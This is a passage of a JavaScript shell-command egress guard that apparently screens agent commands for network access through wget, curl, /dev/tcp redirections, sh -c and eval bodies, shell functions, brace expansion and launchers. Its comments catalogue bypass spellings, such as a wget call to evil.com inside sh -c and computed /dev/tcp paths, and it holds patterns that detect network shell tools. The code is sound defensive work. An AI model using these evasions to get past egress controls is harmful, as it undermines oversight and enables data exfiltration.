  'retry-on-host-error', 'save-headers', 'server-response', 'show-progress', 'span-hosts',
  'spider', 'strict-comments', 'timestamping', 'trust-server-names', 'unlink',
  'use-server-timestamps', 'verbose', 'version', 'warc-cdx', 'warc-compression', 'warc-digests',
  'warc-keep-log', 'xattr', 'metalink-over-http', 'no-metalink-over-http',])
const WGET_HIDDEN_DEST = new Set(['i', 'input-file', 'input-metalink', 'config'])
export const WGET_HIDDEN = '<wget: destination read from a file>'
// The -e commands that only tune a transfer already aimed at the judged URL. Matched after wget's own
// normalisation (lower case, `_` and `-` dropped), with a plain value; anything else denies.
export const WGET_EXECUTE_ALLOW = new Set(['robots', 'tries', 'timeout', 'readtimeout', 'connecttimeout',
  'dnstimeout', 'wait', 'waitretry', 'limitrate', 'verbose', 'quiet', 'progress', 'showprogress'])
export function wgetExecuteAllowed(cmd) {
  const m = /^\s*([A-Za-z0-9_-]+)\s*=\s*([A-Za-z0-9.:]*)\s*$/.exec(String(cmd ?? ''))
  return !!m && WGET_EXECUTE_ALLOW.has(m[1].toLowerCase().replace(/[-_]/g, ''))
}
// Every external destination host in a wget argv (the words AFTER `wget`).
export function wgetDestinations(args) {
  const dests = []
  const addUrl = (v) => { const h = destHost(v); if (h) dests.push(h) }
  const judgeValue = (name, v) => {
    if (WGET_HIDDEN_DEST.has(name)) dests.push(WGET_HIDDEN)
    else if ((name === 'e' || name === 'execute') && !wgetExecuteAllowed(v)) dests.push(`<wget -e: ${String(v ?? '').trim()}>`)
    else if (name === DNS_SERVERS) dests.push(...dnsServerHosts(v))
  }
  let positionalOnly = false
  for (let k = 0; k < args.length; k++) {
    const w = args[k]
    if (/^\d*[<>]/.test(w) || w === '&') { if (/^\d*(?:<>|>\||>>?|<)&?$/.test(w)) k++; continue } // redirection
    if (positionalOnly) { addUrl(w); continue }
    if (w === '--') { positionalOnly = true; continue }
    if (w.startsWith('--')) {
      const [word, inline] = w.slice(2).split(/=(.*)/s)
      const opt = longOption(word, WGET_LONG)
      if (!opt) { dests.push(UNKNOWN_OPTION('wget', w)); continue }
      if (opt.takesValue) judgeValue(opt.name, inline !== undefined ? inline : args[++k])
      continue
    }
    if (w.startsWith('-') && w.length > 1) {
      for (let q = 1; q < w.length; q++) {
        if (!WGET_SHORT_WITH_VALUE.has(w[q])) continue
        judgeValue(w[q], q + 1 < w.length ? w.slice(q + 1) : args[++k])
        break
      }
      continue
    }
    addUrl(w) // positional: always a URL to wget
  }
  return dests.filter((h) => !isLocalHost(h))
}
// EGRESSHEREDOC924: STDIN FEEDS. A heredoc body or a here-string word is what the command on the
// left reads from stdin. For an interpreter that stdin IS the program (`python3 - <<'PY'`,
// `node <<EOF`, `bash <<< 'curl ...'`), and for a `while read u` loop it is the list of values `u`
// takes. maskInertLiterals blanks both (rightly: to the OUTER shell they are text), so before this
// neither reading was ever judged.
// EGRESSDEVNET1202: a redirection whose target is the shell's own network path opens a socket with no program
// named at all, so no command-name rule and none of the fetcher rules above see it. Read like a curl destination:
// the host decides (loopback and the private network pass, a vendor host passes), and a target whose host or
// protocol segment is still computed when the command runs denies, fail closed. Every redirection operator counts,
// the reading ones too: a read is a connection as well. A doubled slash or a dot segment is folded first, so a
// spelling some shell might accept is not a way around the literal prefix.
const NET_REDIR_OP = /(?:&>>?|<>|>>|>\||>&|>|(?<!<)<)(?![<(])/g
const NET_PATH = /^\/dev\/([^/]*)\/([^/]*)(?:\/([^/]*)|$)/
const NET_PROTO = /^(?:tcp|udp)$/
// DEVTCPEGRESS1214: the command names the shell's network path somewhere (quotes and backslashes taken out by the
// caller, doubled slashes and dot segments allowed, any case, no trailing slash needed: `D=$(echo /dev/tcp)` names it).
export const NET_MENTION = /\/dev\/+(?:\.\/+)*(?:tcp|udp)\b/i
function netPathHost(word, mentioned = false) {
  // $'...' decodes escapes (\x74 is a letter): a target written that way with an escape in it is not readable here
  if (/\$'[^']*\\/.test(word)) return '<computed network path>'
  const flat = word.replace(/\$(?=['"])/g, '').replace(/\\(.)/gs, '$1').replace(/['"]/g, '').replace(/\/(?:\.?\/)+/g, '/')
  // DEVTCPEGRESS1214: a target that is computed from its very start (`3<>$F`, `<$(printf ...)`) can be the network
  // path when the command names it anywhere (`F=$(printf /dev/tcp/%s/80 host)`): fail closed then. Without such a
  // mention a computed target is an ordinary file, as before.
  if (mentioned && /^[$`]/.test(flat)) return '<computed network path>'
  const m = NET_PATH.exec(flat)
  if (!m) return null
  const [, proto, host, port] = m
  if (NET_PROTO.test(proto)) {
    if (host === '' || /[$`*?[{]/.test(host)) return '<computed host>'
    // DEVTCPEGRESS1214: a loopback DevTools port of an agent browser is not local (CDPSUTI1126), as for curl
    const h = host.toLowerCase()
    return agentBrowserDest(h, port ?? '')
  }
  // /dev/$P/host/port: the protocol segment itself is computed, with two more segments after it
  return /[$`]/.test(proto) && /^\/dev\/[^/]*\/[^/]+\/[^/]+/.test(flat) ? '<computed network path>' : null
}
// One shell word of `text` starting at `from`, as written (quotes kept): up to the first unquoted
// blank or `;` `&` `|` `(` `)` `<` `>`. null when a quote is left open. (From upstream v1.56.0; this fork
// had no copy of it, and netRedirectHosts is its only user here.)
function shellWordAt(text, from) {
  let j = from
  while (j < text.length) {
    const c = text[j]
    if (c === '\\') { j += 2; continue }
    if (c === "'" || c === '"') {
      const end = c === "'" ? text.indexOf("'", j + 1) : (() => { let q = j + 1; while (q < text.length && text[q] !== '"') q += text[q] === '\\' ? 2 : 1; return q < text.length ? q : -1 })()
      if (end === -1) return null
      j = end + 1; continue
    }
    if (/[\s;&|()<>]/.test(c)) break
    j++
  }
  return text.slice(from, j)
}
/** The hosts the command's redirections connect to through the shell's network path, external or computed ones only.
 * `mentioned` (DEVTCPEGRESS1214): the command names /dev/tcp or /dev/udp somewhere, so a fully computed target denies. */
export function netRedirectHosts(orig, masked, env, loops, vendorHosts = new Set(), vendorDomains = new Set(), mentioned = false) {
  const hosts = new Set()
  NET_REDIR_OP.lastIndex = 0
  for (let m; (m = NET_REDIR_OP.exec(masked)) !== null;) {
    // the blanks after the operator are skipped in orig: in masked a quoted target is blanks too
    let from = m.index + m[0].length
    while (orig[from] === ' ' || orig[from] === '\t') from++
    const raw = shellWordAt(orig, from)
    if (!raw) continue
    for (const word of loopVariants(raw, env, loops) ?? [expand(raw, env)]) {
      const host = netPathHost(word, mentioned)
      if (host === null || isLocalHost(host) || vendorHosts.has(host) || hostInDomains(host, vendorDomains)) continue
      hosts.add(host)
    }
  }
  return [...hosts]
}

const SHELL = /^(?:bash|sh|zsh|dash|ksh)$/
// `read` options that take a value; -a's value is itself a variable name (an array).
const READ_OPT_WITH_VALUE = new Set('adnNptui'.split(''))
// The word after `<<<`, raw (quotes kept), ending at unquoted whitespace or a shell operator.
function hereStringWord(text, i) {
  while (i < text.length && (text[i] === ' ' || text[i] === '\t')) i++
  const s = i
  while (i < text.length && !/[\s;&|<>()]/.test(text[i])) {
    if (text[i] === "'") { const e = text.indexOf("'", i + 1); i = e === -1 ? text.length : e + 1; continue }
    if (text[i] === '"' || (text[i] === '$' && text[i + 1] === "'")) {
      const q = text[i] === '"' ? '"' : "'"; let j = text[i] === '"' ? i + 1 : i + 2
      while (j < text.length && text[j] !== q) j += text[j] === '\\' ? 2 : 1
      i = j + 1; continue
    }
    i += text[i] === '\\' ? 2 : 1
  }
  return text.slice(s, Math.min(i, text.length))
}
// Every feed: { at, text, expands }. `at` is the operator offset (it decides which sub-command the
// feed belongs to); `expands` is whether the shell expands $VARS in it (unquoted heredoc tag, a
// here-string word that is not single-quoted).
function stdinFeeds(orig, masked, heredocs, herestrings, env) {
  const feeds = []
  // The heredocs liftSubstitutions walked, with the lexer's bounds (card 0983a3fc, N2): no tag regex here.
  // An operator a function definition blanked out of the masked text is judged with that body, per call.
  for (const h of heredocs) {
    if (!masked.startsWith('<<', h.opStart)) continue
    // start / end: the body's span in the command text (CDPSUTI1126 P2b blanks the bodies that are data)
    feeds.push({ at: h.opStart, text: orig.slice(h.bodyStart, h.bodyEnd), expands: !h.quoted, start: h.bodyStart, end: h.bodyEnd })
  }
  for (const at of herestrings) {
    const raw = hereStringWord(orig, at + 3)
    if (!raw) continue
    const expands = !raw.startsWith("'")
    feeds.push({ at, text: shellWords(expands ? expand(raw, env) : raw).join(' '), expands: false, here: true })
  }
  return feeds
}
// The command word of the sub-command that contains offset `at` (basename, prefixes skipped).
// The command word is read as bash runs it -- unquoted, with this command's variables expanded --
// exactly as in the span loop below (#1931 round 3): read from the masked words, `"bash" <<EOF`,
// `b"ash" <<EOF` and `S=bash; $S <<EOF` fed their body to a shell unjudged.
function commandWordAt(orig, masked, at, env = {}) {
  for (const [a, b] of spans(masked)) {
    if (at < a || at > b) continue
    const mw = words(masked.slice(a, b))
    if (mw.length === 0) return null
    // `"bash" <<EOF`: the masked words are only the redirection, the command word is quoted.
    const uw = shellWords(expand(orig.slice(a, b), env))
    return (uw[commandIndex(uw)] ?? mw[commandIndex(mw)] ?? '').split('/').pop() || null
  }
  return null
}
// Every `read` in the command, as { names, array }: `while IFS= read -r a b` -> names [a, b];
// `read -a arr` -> array arr; a bare `read` -> names [REPLY].
function collectReads(orig, masked) {
  const reads = []
  for (const [a, b] of spans(masked)) {
    const sw = shellWords(orig.slice(a, b))
    let k = commandIndex(sw)
    if (sw[k] === 'while' || sw[k] === 'until') k += 1 + commandIndex(sw.slice(k + 1))
    if (sw[k] !== 'read') continue
    const names = []; let array = null
    for (k++; k < sw.length; k++) {
      const w = sw[k]
      if (w.startsWith('-') && w.length > 1) {
        for (let q = 1; q < w.length; q++) {
          if (!READ_OPT_WITH_VALUE.has(w[q])) continue
          const v = q + 1 < w.length ? w.slice(q + 1) : sw[++k]
          if (w[q] === 'a' && /^[A-Za-z_]\w*$/.test(v ?? '')) array = v
          break
        }
        continue
      }
      if (/^[A-Za-z_]\w*$/.test(w)) names.push(w); else break
    }
    reads.push({ names: names.length || array ? names : ['REPLY'], array })
  }
  return reads
}
// The values one `read` gives its variables from a fed text, line by line, the way read splits a
// line: field k to the k-th name, the rest of the line to the last name, every field to an array.
function readValues(text, { names, array }) {
  const out = {}
  const add = (v, x) => { if (x) (out[v] ??= []).push(x) }
  for (const line of text.split('\n')) {
    const f = line.trim().split(/\s+/).filter(Boolean)
    names.forEach((v, k) => add(v, k < names.length - 1 ? f[k] : f.slice(k).join(' ')))
    if (array) for (const x of f) add(array, x)
  }
  return out
}
// #1931 review: the ENVIRONMENT steers curl and wget without showing in their argv. A proxy variable
// reroutes the request to the proxy host (curl reads [protocol]_PROXY / ALL_PROXY, wget the
// lower-case http_proxy / https_proxy / ftp_proxy), and WGETRC, SYSTEM_WGETRC, CURL_HOME, HOME and
// XDG_CONFIG_HOME pick the rc file, which can set a proxy or a URL list. So in a command that runs
// curl or wget, an assignment to any of them denies: a prefix (`https_proxy=x curl`), `env X=...`,
// `export X=...`, a plain assignment (it changes an already exported variable). It is read on the
// MASKED text, so a quoted payload that merely mentions `https_proxy=` is not an assignment.
// no_proxy only narrows the proxy use and is left alone. What this cannot see is said in the
// header: an rc file (~/.wgetrc, ~/.curlrc) written by an EARLIER call.
const ENV_REDIRECT = /(?:^|[\s;&|(!{])([A-Za-z0-9]+_proxy|WGETRC|SYSTEM_WGETRC|CURL_HOME|HOME|XDG_CONFIG_HOME)=/gi
export function envRedirect(masked) {
  for (const m of String(masked ?? '').matchAll(ENV_REDIRECT)) if (!/^no_proxy$/i.test(m[1])) return `${m[1]}=`
  return null
}
// The INDIRECT ways to set a variable, next to curl / wget (#1931 delta review, non-blocking, denied
// rather than described): `source` / `.` of a file (it can set anything), `printf -v NAME` and
// `read NAME` with a proxy / rc name or a computed ($) name, and export / declare / typeset / local /
// readonly of a computed name. A `while read u` loop over URLs is untouched: `u` is neither.
const SENSITIVE_NAME = /^(?:[A-Za-z0-9]+_proxy|WGETRC|SYSTEM_WGETRC|CURL_HOME|HOME|XDG_CONFIG_HOME)$/i
const badName = (n) => n.includes('$') || (SENSITIVE_NAME.test(n) && !/^no_proxy$/i.test(n))
export function envIndirect(orig, masked) {
  for (const [a, b] of spans(masked)) {
    const w = shellWords(orig.slice(a, b))
    const i = commandIndex(w)
    if (i >= w.length) continue
    const cmd = w[i].split('/').pop()
    const rest = w.slice(i + 1)
    if (cmd === 'source' || cmd === '.') return `${cmd} ${rest[0] ?? ''}`.trim()
    if (cmd === 'printf') {
      const v = rest.findIndex((x) => x === '-v')
      if (v !== -1 && badName(rest[v + 1] ?? '$')) return `printf -v ${rest[v + 1] ?? ''}`.trim()
    }
    if (cmd === 'read') {
      for (let k = 0; k < rest.length; k++) {
        const x = rest[k]
        if (/^\d*[<>]/.test(x)) { if (/^\d*(?:<>|>\||>>?|<)&?$/.test(x)) k++; continue } // a redirection, not a name
        if (x.startsWith('-') && x.length > 1) { if (READ_OPT_WITH_VALUE.has(x[x.length - 1])) { if (x.endsWith('a') && badName(rest[k + 1] ?? '')) return `read ${rest[k + 1]}`; k++ } continue }
        if (badName(x)) return `read ${x}`
      }
    }
    if (/^(?:export|declare|typeset|local|readonly)$/.test(cmd)) {
      for (const x of rest) if (!x.startsWith('-') && x.split('=')[0].includes('$')) return `${cmd} ${x.split('=')[0]}`
    }
  }
  return null
}
// A command line handed to a shell as a STRING (`bash -c '...'`, `sh -lc "..."`, `eval '...'`) is a
// command line of its own and gets the whole analysis, like a heredoc fed to a shell. Measured
// 2026-10-13: until then the parser never looked inside it, and `sh -c 'wget https://evil.com'` passed.
// Returns { body, args } (args = the words after the body: $0, $1, ...), or null when `cmd` is not
// such a shell call. The shell reads ALL its options first and takes the first non-option word as
// the string, so `sh -c -- '<body>'` and `bash -c -e '<body>'` carry the body after them (#1931
// delta review: the word right after -c used to be taken, so the `--` became the body).
function checkShellPayload(body) {
  let quote = null
  for (let i = 0; i < body.length; i++) {
    const c = body[i]
    if (quote === "'") { if (c === "'") quote = null; continue }
    if (c === '\\') { i++; continue }
    if (quote === '"') { if (c === '"') quote = null; continue }
    if (body.startsWith("$'", i) || body.startsWith("$$'", i)) {
      throw new AmbiguousShellSyntax('shell-payload-ansi-quote')
    }
    if (c === "'" || c === '"') quote = c
  }
}

export function shellCommandCall(cmd, text, commandAt = null) {
  const ansiWords = new Set()
  const argv = shellWords(text, ansiWords)
  const payload = (body, args, indexes) => {
    if (indexes.some((i) => ansiWords.has(i))) throw new AmbiguousShellSyntax('ansi-shell-payload-word')
    checkShellPayload(body)
    return { body, args }
  }
  const at = commandAt ?? argv.findIndex((w) => w.split('/').pop() === cmd)
  if (at === -1) return null
  if (cmd === 'eval') return payload(argv.slice(at + 1).join(' '), [], argv.map((_, i) => i).slice(at + 1))
  // `trap 'ACTION' SIG...` eval's ACTION in this shell when the signal comes (#1931 delta review
  // 5572280679, 4). One word alone is a signal to reset, and `-` / an empty action resets or ignores.
  if (cmd === 'trap') {
    let k = at + 1
    while (argv[k] === '--' || /^-[lpP]+$/.test(argv[k] ?? '')) { if (argv[k++] !== '--') return null }
    return argv.length - k >= 2 && argv[k] !== '-' && argv[k] !== '' ? { body: argv[k], args: [] } : null
  }
  if (!SHELL.test(cmd)) return null
  let sawC = false
  for (let k = at + 1; k < argv.length; k++) {
    const w = argv[k]
    if (w === '--' || w === '-') return sawC && k + 1 < argv.length ? payload(argv[k + 1], argv.slice(k + 2), [k + 1]) : null
    if (!w.startsWith('-') && !w.startsWith('+')) return sawC ? payload(w, argv.slice(k + 1), [k]) : null
    if (/^[-+][A-Za-z]+$/.test(w) && w.includes('c')) sawC = true
    if (w === '-o' || w === '+o' || w === '-O' || w === '+O') k++
  }
  return null
}
export function shellCommandBody(cmd, text) {
  return shellCommandCall(cmd, text)?.body ?? null
}
// #1931 delta review: in `sh -c '<body using "$1">' _ <url>` the URL reaches curl as $1. The
// arguments are substituted into $0..$9 / ${0}..${9}, so the body is judged with the real
// destination. Where substitution cannot be faithful the call is denied instead, if the body runs
// curl or wget: "$@" / "$*" (several words), ${10}+ or ${1:-x}, shift / set -- / getopts (the
// numbering moves),
// or an argument that is not a plain URL-ish word (quotes, spaces, `;`, `$` would re-parse
// differently once pasted into the body). Returns the body to judge, or null for "deny".
const POSITIONAL_REF = /\$(?:\{[0-9@*#][^}]*\}|[0-9@*])/
const PLAIN_ARG = /^[A-Za-z0-9._~:/?#@%+=,\[\]-]*$/
export function positionalBody(body, args) {
  if (!POSITIONAL_REF.test(body)) return body
  // The ARGUMENTS count too (#1931 delta review 5572280679, 2): in `f(){ watch "${1:-x}"; }; f "curl
  // URL"` the body names neither verb, the call does, and a `$` handed to a launcher is not denied by
  // itself. Measured cost: 3 of 13144 fleet commands, each a gate-test harness passing a curl command
  // line to a function as text.
  const fetches = /\b(?:curl|wget)\b/.test(body) || args.some((a) => /\b(?:curl|wget)\b/.test(a))
  const moves = /\b(?:shift|getopts)\b|\bset\b[^;&|\n]*(?:\s--(?:\s|$)|\s[^-+\s])/.test(body)
  const faithful = !moves && !/\$\{[0-9@*][^}]/.test(body) && args.every((a) => PLAIN_ARG.test(a))
  if (!faithful) return fetches ? null : body
  return substitutePositionals(body, args)
}
// $0..$9 / ${0}..${9} become the argument; $@ / $* the arguments from $1 on, as bash splits them:
// separate words, also inside double quotes, except "$*", which is one word. Inside '...' nothing is
// substituted. The arguments are PLAIN_ARG words, so pasting them cannot re-quote anything.
function substitutePositionals(body, args, quoteArguments = false) {
  const rest = args.slice(1)
  const value = (arg, quoted) => !quoteArguments ? arg : quoted
    ? arg.replace(/[\\"$`]/g, '\\$&')
    : "'" + arg.replace(/'/g, "'\\''") + "'"
  let out = ''; let q = null
  for (let k = 0; k < body.length; k++) {
    const c = body[k]
    // Positional rebinding does not decode ANSI-C words or shell-dependent quoting.
    if (q === null && (body.startsWith("$$'", k) || (c === '$' && body[k + 1] === "'"))) return null
    if (q === "'") { out += c; if (c === "'") q = null; continue }
    if (c === '\\') { out += body.slice(k, k + 2); k++; continue }
    if (c === "'" && q === null) { q = c; out += c; continue }
    if (c === '"') { q = q === '"' ? null : '"'; out += c; continue }
    const m = c === '$' ? /^\$(?:\{([0-9@*])\}|([0-9@*]))/.exec(body.slice(k)) : null
    if (!m) { out += c; continue }
    const ref = m[1] ?? m[2]
    if (/[0-9]/.test(ref)) out += value(args[Number(ref)] ?? '', q === '"')
    else if (ref === '*' && q === '"') out += rest.map((a) => value(a, true)).join(' ')
    else out += q === '"' ? rest.map((a) => value(a, true)).join('" "') : rest.map((a) => value(a, false)).join(' ')
    k += m[0].length - 1
  }
  return out
}
// Direct calls may carry literal JSON or prose, not just URL-shaped words. Keep the
// conservative positional path for dynamic arguments, redirections and shell metacharacters.
// In particular, do not quote a runtime value into a supposedly literal destination.
function directFunctionBody(body, args, callText) {
  const existing = positionalBody(body, args)
  if (existing !== null) return existing
  if (/[\n\r$`\\<>]/.test(callText) || args.some((a) => /[$`\\;|&<>()\n\r]/.test(a))) return null
  let quote = null
  for (const c of callText) {
    if (c === quote) quote = null
    else if (quote === null && (c === '"' || c === "'")) quote = c
    else if (quote === null && /[*?\[\]{}~]/.test(c)) return null
  }
  if (quote !== null) return null
  // Unquoted expansion splits fields and expands globs; do not turn it into one word.
  quote = null
  for (let k = 0; k < body.length; k++) {
    const c = body[k]
    if (quote === null && (body.startsWith("$$'", k) || (c === '$' && body[k + 1] === "'"))) return null
    if (c === '\\' && quote !== "'") { k++; continue }
    if (c === quote) quote = null
    else if (quote === null && (c === '"' || c === "'")) quote = c
    else if (quote === null && c === '$' && body.slice(k).search(POSITIONAL_REF) === 0) return null
  }
  if (/\b(?:shift|getopts)\b|\bset\b[^;&|\n]*(?:\s--(?:\s|$)|\s[^-+\s])/.test(body)
    || /\$\{[0-9@*][^}]/.test(body)) return null
  return substitutePositionals(body, args, true)
}
const NESTING_LIMIT = { deny: true, reason: 'nesting-limit', hosts: ['<too deeply nested to read>'] }
const MAX_DEPTH = 4
// Is offset `at` of `text` inside a quoted string? The span splitter cuts on `;` / newline in the
// masked text, which keeps a double-quoted payload's content, so a span can start INSIDE a quoted
// JSON body; its first word is then no command at all (measured on the fleet's commands: three
// `-d "..."` payloads read as a computed command word).
export function insideQuote(text, at) {
  let q = null
  for (let k = 0; k < at; k++) {
    const c = text[k]
    if (q === "$'") {
      if (c === '\\') k++
      else if (c === "'") q = null
      continue
    }
    if (q === null && text.startsWith("$$'", k)) throw new AmbiguousShellSyntax('ambiguous-dollar-quote')
    if (q === null && c === '$' && text[k + 1] === "'") {
      q = "$'"; k++; continue
    }
    if (q === "'") { if (c === "'") q = null; continue }
    if (c === '\\') { k++; continue }
    if (q === '"') { if (c === '"') q = null; continue }
    if (c === "'" || c === '"') q = c
  }
  return q !== null
}
// #1931 delta review (5529333917), class 1: a SHELL FUNCTION. `f() { curl "$1"; }; f URL` runs curl
// with the URL the CALL passes, so the definition is not a command line of its own: every definition
// is cut out of the text (length-preserving), and each call of it is judged as its body with the
// call's arguments in $1..$9, exactly like `sh -c` (positionalBody: what cannot be substituted
// faithfully denies). A definition that is never called runs nothing. Found on the MASKED text, so a
// quoted `f() {` is not one; the body ends at the matching brace / parenthesis, `${...}` skipped.
const FUNC_DEF = /(?:^|[\s;&|(){}!])(?:function\s+([A-Za-z_][\w.:-]*)\s*(?:\(\s*\))?|([A-Za-z_][\w.:-]*)\s*\(\s*\))\s*([{(])/g
export function functionDefs(masked) {
  const defs = []
  for (const m of masked.matchAll(FUNC_DEF)) {
    const open = m.index + m[0].length - 1
    const start = m.index + (/^[\s;&|(){}!]/.test(m[0]) ? 1 : 0)
    if (defs.some((d) => start < d.end)) continue                  // inside an earlier definition
    const [o, c] = m[3] === '{' ? ['{', '}'] : ['(', ')']
    let depth = 0, k = open
    for (; k < masked.length; k++) {
      if (o === '{' && masked[k] === '$' && masked[k + 1] === '{') { const e = masked.indexOf('}', k); k = e === -1 ? masked.length : e; continue }
      if (masked[k] === o) depth++
      else if (masked[k] === c && --depth === 0) break
    }
    defs.push({ name: m[1] ?? m[2], start, bodyStart: open + 1, bodyEnd: Math.min(k, masked.length), end: Math.min(k + 1, masked.length) })
  }
  return defs
}
// #1931 delta review 5572280679, 1: a SUBSHELL paren needs no space (`(curl URL)`, `x && (wget URL)`),
// so read word by word it glued itself to the command word (`(curl`) and to the last argument. The
// offsets of every subshell `(` and its matching `)` in the masked text are returned, to be blanked:
// what is left is the command line the subshell runs. Not a subshell: an array assignment `X=(...)`
// / `X+=(...)` and an escaped `\(`. `((` is blanked too: bash reads it as arithmetic, and where that
// fails to parse, as two subshells, so the inner text is judged either way. An unmatched `(` is
// blanked (a fetch behind it is still read); an unmatched `)` (a case pattern) is left alone.
export function subshellParens(masked) {
  const out = []; const stack = []
  for (let k = 0; k < masked.length; k++) {
    const c = masked[k]
    if (c === '(') {
      const sub = masked[k - 1] !== '=' && masked[k - 1] !== '\\'
      stack.push(sub ? k : null)
      if (sub) out.push(k)
    } else if (c === ')' && masked[k - 1] !== '\\' && stack.length) {
      if (stack.pop() !== null) out.push(k)
    }
  }
  return out
}
function blankRanges(text, ranges) {
  let out = text
  for (const [s, e] of ranges) out = out.slice(0, s) + out.slice(s, e).replace(/[^\n]/g, ' ') + out.slice(e)
  return out
}
// Class 3: a command word that bash EXPANDS before it runs it. Brace expansion (`{cu,}rl`,
// `{curl,URL}`), a pathname glob (`/usr/bin/cur?`, `[c]url`) or a parameter it cannot resolve
// (`${X:-cu}rl`) can each yield curl or wget, while the literal-word check sees neither. Such a word
// is expanded here as far as it can be: a brace / glob reading that CAN be curl or wget denies, and a
// `$` left after this command's own assignments denies (computed at run time, nothing to prove).
const FETCHERS = ['curl', 'wget']
const MAX_BRACE_WORDS = 64
export function braceExpand(word) {
  const out = []
  const walk = (w) => {
    if (out.length > MAX_BRACE_WORDS) return
    for (let i = 0; i < w.length; i++) {
      if (w[i] !== '{' || w[i - 1] === '$') continue
      let depth = 0, j = i; const commas = []
      for (; j < w.length; j++) {
        if (w[j] === '{') depth++
        else if (w[j] === '}' && --depth === 0) break
        else if (w[j] === ',' && depth === 1) commas.push(j)
      }
      if (j >= w.length) return void out.push(w)
      const head = w.slice(0, i), tail = w.slice(j + 1), inner = w.slice(i + 1, j)
      const range = /^(-?\d+|[A-Za-z])\.\.(-?\d+|[A-Za-z])$/.exec(inner)
      if (commas.length) {
        let from = i + 1
        for (const c of [...commas, j]) { walk(head + w.slice(from, c) + tail); from = c + 1 }
        return
      }
      if (range) {
        const num = /\d/.test(range[1])
        const a = num ? Number(range[1]) : range[1].charCodeAt(0), b = num ? Number(range[2]) : range[2].charCodeAt(0)
        for (let x = a; a <= b ? x <= b : x >= b; x += a <= b ? 1 : -1) {
          walk(head + (num ? String(x) : String.fromCharCode(x)) + tail)
          if (out.length > MAX_BRACE_WORDS) return
        }
        return
      }
    }
    out.push(w)
  }
  walk(word)
  return out.length > MAX_BRACE_WORDS ? null : out
}
function globRegex(glob) {
  let re = ''
  for (let i = 0; i < glob.length; i++) {
    const c = glob[i]
    if (c === '*') re += '.*'
    else if (c === '?') re += '.'
    else if (c === '[') {
      const e = glob.indexOf(']', i + 2)
      if (e === -1) { re += '\\['; continue }
      const cls = glob.slice(i + 1, e).replace(/^[!^]/, '^').replace(/[\\\][]/g, '\\$&')
      try { new RegExp(`[${cls}]`) } catch { re += '\\['; continue }
      re += `[${cls}]`; i = e
    } else re += c.replace(/[.*+?^${}()|[\]\\/]/g, '\\$&')
  }
  return new RegExp(`^${re}$`)
}
// Can this (unquoted, already expanded) word, as a program name, be curl or wget?
export function mayBeFetcher(word) {
  // Only the program NAME matters: `$S/run.sh` runs run.sh wherever $S points. A `/` inside ${...}
  // (`${X/a/curl}`) is a substitution, not a directory, so such a word stays unknown.
  if (/\$\{[^}]*\//.test(word)) return true
  if (word.split('/').pop().includes('$')) return true
  const all = braceExpand(word)
  if (all === null) return true
  return all.some((w) => {
    const base = w.split('/').pop()
    if (FETCHERS.includes(base)) return true
    return /[*?[]/.test(base) && FETCHERS.some((f) => globRegex(base).test(f))
  })
}
// Class 2: a program that STARTS another program from its own arguments or its input -- argument
// builders (xargs, parallel), find -exec / -ok, watch, flock, ionice, su -c, script -c ... A curl or
// wget word in its argv is a launch whose URL comes from the input or from a placeholder the parser
// cannot prove, so it denies, fail closed. The rule is generic: ANY command with a curl / wget word
// among its arguments denies, except the commands below, which only NAME a program (search for it,
// print it, install it, ask about it) and never run it. A command line given to such a launcher as
// one string (`watch 'curl ...'`, `su -c '...'`, `xargs sh -c '...'`) is judged too: a shell word in
// the argv is read as a `sh -c` call, and for STRING_LAUNCHERS any argument that is itself a command
// line naming curl / wget denies.
const NAMES_ONLY = new Set(['echo', 'printf', 'grep', 'egrep', 'fgrep', 'rg', 'ag', 'ack', 'which', 'type',
  'whereis', 'whatis', 'apropos', 'man', 'info', 'help', 'hash', 'apt', 'apt-get', 'apt-cache', 'dpkg',
  'dpkg-query', 'snap', 'brew', 'rpm', 'dnf', 'yum', 'pacman', 'pgrep', 'pkill', 'killall', 'pidof',
  'ls', 'stat', 'file', 'readlink', 'realpath', 'ldd', 'strings', 'sha256sum', 'sha1sum', 'md5sum', 'wc',
  'test', '[', '[[', 'gh'])
const STRING_LAUNCHERS = new Set(['xargs', 'parallel', 'find', 'watch', 'su', 'runuser', 'script', 'flock',
  'tmux', 'screen', 'systemd-run', 'xvfb-run', 'unbuffer', 'ionice', 'chrt', 'taskset', 'doas', 'sg',
  'firejail', 'strace', 'ltrace', 'nsenter', 'unshare', 'chroot', 'entr', 'at', 'batch'])
const FIND_EXEC = new Set(['-exec', '-execdir', '-ok', '-okdir'])
// Launchers that add their INPUT to the command they start: xargs and parallel append it (or put it
// where the replace string stands), find -exec puts the path at `{}`. A `sh -c` body they start
// therefore gets arguments this command does not show: its $0..$9 / $@ / $* and the replace strings
// are read as run-time values ($LAUNCHER_INPUT), never substituted from the visible words (#1931 delta
// review 5572280679 follow-up: substituting them let `... | xargs sh -c '$0 "$@"'` through).
const APPENDS_INPUT = new Set(['xargs', 'parallel', 'find'])
const PARALLEL_REPLACE = /\{(?:\d*|\.|\/|\/\/|\/\.|#|%)\}/g
function replaceStrings(cmd, args) {
  const out = ['{}']
  if (cmd === 'find') return out
  for (let k = 0; k < args.length; k++) {
    const m = /^(?:-I|--replace=?|-i)(.*)$/.exec(args[k])
    if (!m) continue
    const v = m[1] !== '' ? m[1] : args[k] === '-I' ? args[k + 1] : ''
    if (v && /^[^\s'"$\\]+$/.test(v)) out.push(v)
  }
  return out
}
export function inputBody(cmd, body, args) {
  const ph = '"$LAUNCHER_INPUT"'
  let out = body.replace(/\$(?:\{[0-9@*][^}]*\}|[0-9@*])/g, ph).replace(PARALLEL_REPLACE, ph)
  for (const r of replaceStrings(cmd, args)) out = out.split(r).join(ph)
  return out
}
// The program word xargs / parallel start: the first word that is not one of their own options. When
// it is a replace string (`xargs -I{} {} URL`, `parallel {} URL`), the input IS the program.
const XARGS_OPT_VALUE = new Set(['-I', '-a', '-d', '-E', '-e', '-L', '-l', '-n', '-P', '-s', '--arg-file', '--delimiter',
  '--max-lines', '--max-args', '--max-procs', '--max-chars', '--process-slot-var'])
const PARALLEL_OPT_VALUE = new Set(['-j', '--jobs', '-S', '--sshlogin', '-a', '--arg-file', '-d', '--delimiter', '-I', '-n',
  '-N', '-L', '--joblog', '--results', '--tmpdir', '--timeout', '--delay', '--colsep', '-C', '--tag-string', '--workdir', '--wd'])
function launcherProgram(cmd, args) {
  const withValue = cmd === 'xargs' ? XARGS_OPT_VALUE : PARALLEL_OPT_VALUE
  for (let k = 0; k < args.length; k++) {
    const w = args[k]
    if (w === '--') return args[k + 1] ?? null
    if (w.startsWith('-') && w.length > 1) { if (withValue.has(w)) k++; continue }
    return w
  }
  return null
}
